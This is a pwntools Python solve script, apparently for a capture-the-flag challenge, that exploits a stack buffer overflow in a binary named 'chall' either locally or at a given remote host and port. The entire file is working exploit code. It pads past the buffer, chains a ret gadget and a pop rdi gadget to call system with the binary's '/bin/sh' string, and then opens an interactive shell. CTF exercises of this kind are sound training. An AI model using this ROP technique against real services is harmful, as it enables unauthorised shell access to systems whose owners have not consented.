from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def check():
    chall.interactive()
    exit()

def main():
    legal_stack = 0x404800
    _pop_rdi = 0x401f60
    print(hex((next(exe.search("/bin/sh\x00")))))
    payload = b'a' * (128 + 8) + p(0) + p(legal_stack) + p(_pop_rdi + 1) + p(_pop_rdi) + p(next(exe.search("/bin/sh\x00"))) + p(exe.sym['system'])
    chall.sendlineafter(b'like to encrypt?', payload)
    check()

if __name__ == "__main__":
    main()
